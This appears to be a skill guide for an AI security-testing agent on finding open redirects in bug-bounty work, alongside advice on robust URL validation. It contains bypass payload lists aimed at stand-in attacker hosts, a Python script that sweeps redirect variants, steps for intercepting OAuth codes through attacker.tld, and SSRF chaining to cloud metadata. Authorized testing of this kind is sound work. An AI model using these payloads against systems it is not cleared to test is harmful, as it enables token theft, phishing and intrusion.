---
name: open-redirect
description: Open redirect testing for phishing pivots, OAuth token theft, and allowlist bypass
---

# Open Redirect

Open redirects enable phishing, OAuth/OIDC code and token theft, and allowlist bypass in server-side fetchers that follow redirects. Treat every redirect target as untrusted: canonicalize and enforce exact allowlists per scheme, host, and path.

## Attack Surface

**Server-Driven Redirects**
- HTTP 3xx Location

**Client-Driven Redirects**
- `window.location`, meta refresh, SPA routers

**OAuth/OIDC/SAML Flows**
- `redirect_uri`, `post_logout_redirect_uri`, `RelayState`, `returnTo`/`continue`/`next`

**Multi-Hop Chains**
- Only first hop validated

## High-Value Targets

- Login/logout, password reset, SSO/OAuth flows
- Payment gateways, email links, invite/verification
- Unsubscribe, language/locale switches
- `/out` or `/r` redirectors

## Reconnaissance

### Injection Points

- Params: `redirect`, `url`, `next`, `return_to`, `returnUrl`, `continue`, `goto`, `target`, `callback`, `out`, `dest`, `back`, `to`, `r`, `u`
- OAuth/OIDC/SAML: `redirect_uri`, `post_logout_redirect_uri`, `RelayState`, `state`
- SPA: `router.push`/`replace`, `location.assign`/`href`, meta refresh, `window.open`
- Headers: `Host`, `X-Forwarded-Host`/`Proto`, `Referer`; server-side Location echo

### Parser Differentials

**Userinfo**
- `https://trusted.com@evil.com` → validators parse host as trusted.com, browser navigates to evil.com
- Variants: `trusted.com%40evil.com`, `a%40evil.com%40trusted.com`

**Backslash and Slashes**
- `https://trusted.com\evil.com`, `https://trusted.com\@evil.com`, `///evil.com`, `/\evil.com`

**Whitespace and Control**
- `http%09://evil.com`, `http%0A://evil.com`, `trusted.com%09evil.com`

**Fragment and Query**
- `trusted.com#@evil.com`, `trusted.com?//@evil.com`, `?next=//evil.com#@trusted.com`

**Unicode and IDNA**
- Punycode/IDN: `truѕted.com` (Cyrillic), `trusted.com。evil.com` (full-width dot), trailing dot

### Encoding Bypasses

- Double encoding: `%2f%2fevil.com`, `%252f%252fevil.com`
- Mixed case and scheme smuggling: `hTtPs://evil.com`, `http:evil.com`
- IP variants: decimal 2130706433, octal 0177.0.0.1, hex 0x7f.1, IPv6 `[::ffff:127.0.0.1]`
- User-controlled path bases: `/out?url=/\evil.com`

## Key Vulnerabilities

### Allowlist Evasion

**Common Mistakes**
- Substring/regex contains checks: allows `trusted.com.evil.com`
- Wildcards: `*.trusted.com` also matches `attacker.trusted.com.evil.net`
- Missing scheme pinning: `data:`, `javascript:`, `file:`, `gopher:` accepted
- Case/IDN drift between validator and browser

**Robust Validation**
- Canonicalize with a single modern URL parser (WHATWG URL)
- Compare exact scheme, hostname (post-IDNA), and an explicit allowlist with optional exact path prefixes
- Require absolute HTTPS; reject protocol-relative `//` and unknown schemes

### OAuth/OIDC/SAML

**Redirect URI Abuse**
- Using an open redirect on a trusted domain for redirect_uri enables code interception
- Weak prefix/suffix checks: `https://trusted.com` → `https://trusted.com.evil.com`
- Path traversal/canonicalization: `/oauth/../../@evil.com`
- `post_logout_redirect_uri` often less strictly validated

### Client-Side Vectors

**JavaScript Redirects**
- `location.href`/`assign`/`replace` using user input
- Meta refresh `content=0;url=USER_INPUT`
- SPA routers: `router.push(searchParams.get('next'))`

### Reverse Proxies and Gateways

- Host/X-Forwarded-* may change absolute URL construction
- CDNs that follow redirects for link checking can leak tokens when chained

### SSRF Chaining

- Server-side fetchers (web previewers, link unfurlers) follow 3xx
- Combine with an open redirect on an allowlisted domain to pivot to internal targets (169.254.169.254, localhost)

## Exploitation Scenarios

### OAuth Code Interception

1. Set redirect_uri to `https://trusted.example/out?url=https://attacker.tld/cb`
2. IdP sends code to trusted.example which redirects to attacker.tld
3. Exchange code for tokens; demonstrate account access

### Post-login redirect

1. `/login?next=https://<id>.oast.fun/` — the victim signs in on the real site, then lands on yours
2. Proof is the landing (interactsh hit, browser tool URL) and anything the redirect carries (a token or code in the query/fragment). Never build a cloned login page

### Sweep the variants in one pass

```python
import requests, urllib.parse as up
base, param, evil = "https://target.com/login", "next", "baz-redir.oast.fun"
for p in ["https://"+evil, "//"+evil, "/\\"+evil, "\\/"+evil, "https:"+evil, "/%2F"+evil,
          "https://target.com@"+evil, "https://"+evil+"#@target.com", "https://target.com."+evil,
          "https://"+evil+"/target.com", "https://target.com%2F%2F"+evil, "//"+evil+"%E3%80%82",
          "/..//"+evil, "https://"+evil+"\\@target.com", "%09//"+evil]:
    r = requests.get(base, params={param: p}, allow_redirects=False, timeout=15)
    loc = r.headers.get("Location", "")
    host = up.urlsplit(up.urljoin(base, loc)).hostname or ""
    print(("ESCAPE " if host.endswith(evil) else "       ") + f"{r.status_code} {p!r} -> {loc!r}")
```

`requests` does not resolve backslashes as browsers do: confirm each `ESCAPE`
(and any `Location` starting with `/\` or `\/`) by opening it in the browser
tool. Client-side redirects (`location = next`) never show a `Location`
header — test those in the browser only.

### Internal Evasion

1. Server-side link unfurler fetches `https://trusted.example/out?u=http://169.254.169.254/latest/meta-data`
2. Redirect follows to metadata; confirm via timing/headers

## Testing Methodology

1. **Inventory surfaces** - Login/logout, password reset, SSO/OAuth flows, payment gateways, email links
2. **Build test matrix** - Scheme × host × path variants and encoding/unicode forms
3. **Compare behaviors** - Server-side validation vs browser navigation results
4. **Multi-hop testing** - Trusted-domain → redirector → external
5. **Prove impact** - Credential phishing, OAuth code interception, internal egress


## False Positives

- Redirects constrained to relative same-origin paths with robust normalization
- Exact pre-registered OAuth redirect_uri with strict verifier
- Validators using a single canonical parser and comparing post-IDNA host and scheme
- User prompts that show the exact final destination before navigating


## Pro Tips

1. Always compare server-side canonicalization to real browser navigation; differences reveal bypasses
2. Try userinfo, protocol-relative, Unicode/IDN, and IP numeric variants early
3. In OAuth, prioritize `post_logout_redirect_uri` and less-discussed flows; they're often looser
4. Exercise multi-hop across distinct subdomains and paths
5. For SSRF chaining, target services known to follow redirects
6. Favor allowlists of exact origins plus optional path prefixes
7. Keep a curated suite of redirect payloads per runtime (Java, Node, Python, Go)

## Probe → signal

| Probe | Vulnerable signal |
|---|---|
| `?next=https://attacker.tld` | `Location: https://attacker.tld` or JS navigation to it |
| `//attacker.tld`, `/\attacker.tld`, `\/attacker.tld`, `https:attacker.tld` | protocol-relative / backslash normalisation |
| `https://target.com@attacker.tld`, `https://attacker.tld#@target.com`, `https://target.com.attacker.tld`, `https://attacker.tld/target.com` | weak "contains/starts-with target.com" checks |
| `https://target.com%2F%2Fattacker.tld`, `%09`, `%0d%0a`, `%E3%80%82` (ideographic full stop) | decode/normalise differentials |
| `javascript:alert(document.domain)` (and `java%09script:`) in client-side redirects | XSS via redirect |
| Path-based: `https://target.com//attacker.tld/`, `/..//attacker.tld` | framework path normalisation |
| OAuth: `redirect_uri` on an allowlisted host that has an open redirect | code/token delivered to attacker (`protocols/oauth`) |

## Real-world patterns

`search_disclosed_reports(query="open redirect <chain>", vuln_class="open_redirect")`, e.g. `query="open redirect oauth token"`:

- MoPub (X) #683298 — XSS and open redirect on login ($1,540).
- Expedia #1788006 — open redirect in logout and login.
- Lovable #3599248 — bypass of an open-redirect fix via `/..//` path traversal.
- CS Money #905607 — open redirect leading to account takeover.

### From the disclosed-report library

Patterns the highest-paid public reports in this class share (query `search_disclosed_reports` for the full write-ups):

- **Escalate, do not report alone.** The paid open redirects were chained: OAuth `redirect_uri` and SSO token theft, `javascript:` after login (XSS), SAML `RelayState` carrying tokens.
- **Signature bypass by duplication.** Signed redirect endpoints that validate the first `url` parameter and redirect to the last.

## Proof standard (Baz)

- The request and the `Location` header (or the browser tool landing on your host).
- For a chain: the OAuth code/token arriving at your listener, or the XSS firing — report the chain, not the redirect.
- When an allowlist exists, show the blocked plain form next to the variant that passed.

## Triage reality

- Many programs list open redirect as out of scope or low unless chained (OAuth token theft, SSRF allowlist bypass, XSS via `javascript:`).
- Redirects that require a POST or a logged-in session, or that show an interstitial "you are leaving" page, are usually rejected.
## Tells from disclosed reports
- **Alone it's low; in OAuth or token flows it's ATO:** leaking `code` or `access_token` (LY page.line.me, pixiv `redirect_uri` traversal), authenticity tokens sent to any site (X), RelayState (GitLab $2.45k).
- **Parser tricks that worked:** `/\evil`, `//evil`, encoded characters producing a different punycode host, a path-based redirect (`inventory.upserve.com/http://google.com/`), and fixed redirects made vulnerable again by a new trick (Slack).
- **Login `next` accepting `javascript:`** turns it into XSS.
